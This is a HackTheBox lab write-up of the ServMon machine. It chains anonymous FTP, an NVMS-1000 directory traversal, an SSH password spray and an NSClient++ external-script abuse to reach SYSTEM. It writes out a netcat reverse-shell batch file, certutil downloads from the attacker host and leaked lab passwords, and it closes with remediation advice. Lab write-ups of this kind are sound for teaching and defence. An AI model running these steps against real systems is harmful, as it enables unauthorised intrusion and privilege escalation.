# ServMon — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.154.147 | **Attacker IP:** 10.10.15.130

## Machine info

![ServMon machine card](images/01-machine-card.png)

## Summary

**ServMon** is a HackTheBox machine built around anonymous FTP access that exposes an internal note pointing to a password file, retrieved through a local file inclusion flaw in NVMS-1000. One of the recovered passwords grants SSH access to an NSClient++ installation whose locally readable administrative password enables registering an external script that executes directly as SYSTEM.

**Attack chain:** FTP Anonymous Access → NVMS-1000 Local File Inclusion → SSH Credential Spray → NSClient++ Privilege Escalation → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.154.147

PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           Microsoft ftpd
| ftp-syst: 
|_  SYST: Windows_NT
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_02-28-22  06:35PM       <DIR>          Users
22/tcp   open  ssh           OpenSSH for_Windows_8.0 (protocol 2.0)
| ssh-hostkey: 
|   3072 c7:1a:f6:81:ca:17:78:d0:27:db:cd:46:2a:09:2b:54 (RSA)
|   256 3e:63:ef:3b:6e:3e:4a:90:f3:4c:02:e9:40:67:2e:42 (ECDSA)
|_  256 5a:48:c8:cd:39:78:21:29:ef:fb:ae:82:1d:03:ad:af (ED25519)
80/tcp   open  http
|_http-title: Site doesn't have a title (text/html).
| fingerprint-strings: 
|   GetRequest, HTTPOptions, RTSPRequest: 
|     HTTP/1.1 200 OK
|     Content-type: text/html
|     Content-Length: 340
|     Connection: close
|     AuthInfo: 
|     <!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
|     <html xmlns="http://www.w3.org/1999/xhtml">
|     <head>
|     <title></title>
|     <script type="text/javascript">
|     window.location.href = "Pages/login.htm";
|     </script>
|     </head>
|     <body>
|     </body>
|     </html>
|   NULL: 
|     HTTP/1.1 408 Request Timeout
|     Content-type: text/html
|     Content-Length: 0
|     Connection: close
|_    AuthInfo:
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
5666/tcp open  tcpwrapped
6699/tcp open  napster?
8443/tcp open  ssl/https-alt
| ssl-cert: Subject: commonName=localhost
| Not valid before: 2020-01-14T13:24:20
|_Not valid after:  2021-01-13T13:24:20
|_http-title: Did not follow redirect to /index.html
|_ssl-date: TLS randomness does not represent time
| fingerprint-strings: 
|   FourOhFourRequest, HTTPOptions, RTSPRequest, SIPOptions: 
|     HTTP/1.1 404
|     Content-Length: 18
|     Document not found
|   GetRequest: 
|     HTTP/1.1 302
|     Content-Length: 0
|     Location: /index.html
|     workers
|_    jobs
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-20T22:00:58
|_  start_date: N/A
|_clock-skew: -6s
```

The scan confirmed anonymous FTP access revealing a `Users` directory, alongside a web service on port 80.

Browsing to port 80 confirmed an `NVMS-1000` video-management login page:

![NVMS-1000 login page](images/02-nvms-login-page.png)

## 2. FTP Anonymous Access

The FTP service accepted anonymous credentials:

```
ftp 10.129.154.147
Connected to 10.129.154.147.
220 Microsoft FTP Service
Name (10.129.154.147:kaskamilla): Anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password: 
230 User logged in.
Remote system type is Windows_NT.
```

Listing the root directory revealed a `Users` folder:

```
ftp> ls

02-28-22  06:35PM       <DIR>          Users
226 Transfer complete.
```

Descending into it revealed folders for `Nadine` and `Nathan`:

```
ftp> ls

02-28-22  06:36PM       <DIR>          Nadine
02-28-22  06:37PM       <DIR>          Nathan
226 Transfer complete.
```

`Nadine`'s folder held a `Confidential.txt` file, downloaded for offline reading:

```
ftp> get Confidential.txt
local: Confidential.txt remote: Confidential.txt
226 Transfer complete.
```

Its contents pointed to a password file on `Nathan`'s desktop:

```
cat Confidential.txt
Nathan,

I left your Passwords.txt file on your Desktop.  Please remove this once you have edited it yourself and place it back into the secure folder.

Regards

Nadine
```

`Nathan`'s folder similarly held a `Notes to do.txt` file:

```
ftp> get Notes\ to\ do.txt
local: Notes to do.txt remote: Notes to do.txt
226 Transfer complete.
```

Its contents listed completed and pending administrative tasks:

```
cat Notes\ to\ do.txt
1) Change the password for NVMS - Complete
2) Lock down the NSClient Access - Complete
3) Upload the passwords
4) Remove public access to NVMS
5) Place the secret files in SharePoint
```

## 3. Local File Inclusion via NVMS-1000

A search for public exploits confirmed a known directory traversal affecting the identified application:

```
searchsploit NVMS 1000

Exploit Title                                             |  Path
----------------------------------------------------------|---------------------------------
NVMS 1000 - Directory Traversal                            | hardware/webapps/47774.txt
TVT NVMS 1000 - Directory Traversal                        | hardware/webapps/48311.py
```

The matching entry was copied locally for reference:

```
searchsploit -m hardware/webapps/47774.txt
```

That technique was used directly against the login page, confirmed by reading `win.ini`:

![LFI request for win.ini](images/03-lfi-win-ini-request.png)

![LFI response showing win.ini content](images/04-lfi-win-ini-response.png)

The same technique was then used against the path named in `Confidential.txt`, retrieving `Nathan`'s `Passwords.txt`:

![LFI request for Passwords.txt](images/05-lfi-passwords-request.png)

![LFI response showing the password list](images/06-lfi-passwords-response.png)

## 4. SSH Access via Credential Spray

The leaked passwords were sprayed against both `nathan` and `nadine` over SSH with `nxc`, confirming a valid combination on the last attempt:

```
nxc ssh 10.129.154.147 -u users.txt -p passwords.txt
SSH         10.129.154.147  22     10.129.154.147   [*] SSH-2.0-OpenSSH_for_Windows_8.0
SSH         10.129.154.147  22     10.129.154.147   [-] nathan:1nsp3ctTh3Way2Mars!
SSH         10.129.154.147  22     10.129.154.147   [-] nadine:1nsp3ctTh3Way2Mars!
SSH         10.129.154.147  22     10.129.154.147   [-] nathan:Th3r34r3To0M4nyTrait0r5!
SSH         10.129.154.147  22     10.129.154.147   [-] nadine:Th3r34r3To0M4nyTrait0r5!
SSH         10.129.154.147  22     10.129.154.147   [-] nathan:B3WithM30r4ga1n5tMe
SSH         10.129.154.147  22     10.129.154.147   [-] nadine:B3WithM30r4ga1n5tMe
SSH         10.129.154.147  22     10.129.154.147   [-] nathan:L1k3B1gBut7s@W0rk
SSH         10.129.154.147  22     10.129.154.147   [+] nadine:L1k3B1gBut7s@W0rk  Windows - Shell access!
```

The password was valid for `nadine` over SSH:

```
ssh nadine@10.129.154.147
nadine@10.129.154.147's password: 
```

The user target file was then read directly:

![User target file](images/07-user-flag.png)

## 5. Privilege Escalation via NSClient++

`Notes to do.txt` had already named `NSClient` access as locked down. Its installation directory, `C:\Program Files\NSClient++`, held the service's configuration file:

```
type nsclient.ini
[/settings/default]
password = ew2x6SsGTxjRwXOT
allowed hosts = 127.0.0.1

[/modules]
WEBServer = enabled
Scheduler = enabled
CheckExternalScripts = enabled

[/settings/scheduler/schedules]
foobar = command = foobar

[/settings/external scripts]
allow arguments = true
```

A search for public exploits confirmed a known local privilege escalation affecting this version:

```
searchsploit NSClient++

Exploit Title                                                   |  Path
------------------------------------------------------------------|---------------------------------
NSClient++ 0.5.2.35 - Authenticated Remote Code Execution (RCE)  | json/webapps/48360.txt
NSClient++ 0.5.2.35 - Privilege Escalation                       | windows/local/46802.txt
```

The matching entry was copied locally, detailing abuse of the `external scripts` module described for this version:

```
searchsploit -m windows/local/46802.txt
```

Since `allowed hosts` restricted the application to localhost, an SSH local port forward was used to reach it:

```
ssh -L 8443:127.0.0.1:8443 nadine@10.129.154.147
```

The tunnel reached the `NSClient++` web panel:

![NSClient++ login page](images/08-nsclient-login-page.png)

Logging in with the recovered password succeeded:

![NSClient++ Metrics page after authentication](images/09-nsclient-dashboard.png)

A reverse-shell wrapper, `evil.bat`, calling `nc.exe` from `C:\temp` to match the path used by the documented exploit, was prepared on the attack host:

```
@echo off
c:\temp\nc.exe 10.10.15.130 4444 -e cmd.exe
```

A new `C:\temp` directory was created on the target to match that path:

```
C:\>mkdir temp
```

`nc.exe` was served from the attack host over HTTP and downloaded into `C:\temp` via `certutil`:

```
C:\temp>certutil -split -urlcache -f http://10.10.15.130:8000/nc.exe
****  Online  ****
  0000  ...
  e800
CertUtil: -URLCache command completed successfully.
```

`evil.bat` was downloaded the same way:

```
C:\temp>certutil -split -urlcache -f http://10.10.15.130:8000/evil.bat
****  Online  ****
  0000  ...
  0036
CertUtil: -URLCache command completed successfully.
```

An entry named `foobar` was added under `external scripts`, pointing to `evil.bat`:

![External Scripts entry pointing to evil.bat](images/10-external-scripts.png)

The configuration was saved from the panel's `Changes` menu and reloaded from `Control`. Opening the panel's `Queries` page triggered the `foobar` external script directly.

The reverse shell connected back, landing in the NSClient++ installation directory:

![Reverse shell opened via NSClient++](images/11-shell-caught.png)

SYSTEM privileges were confirmed directly:

```
C:\Program Files\NSClient++>whoami
nt authority\system
```

The root target file was present on the Administrator desktop:

![Root target file](images/12-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| Anonymous FTP access exposed user directories, including a note naming the location of a password file on `Nathan`'s desktop | Disable anonymous FTP access and avoid storing credential hints in network shares |
| `NVMS-1000` was vulnerable to local file inclusion through its login page, allowing arbitrary file reads including the leaked password file | Apply vendor patches for `NVMS-1000` and validate file paths server-side before serving them |
| `NSClient++` stored its administrative password in a locally readable configuration file; its `external scripts` module let an authenticated user register and execute arbitrary commands as `Local System` directly from the `Queries` page | Restrict access to the `NSClient++` installation directory, rotate the administrative password and disable the `external scripts` module when not required |
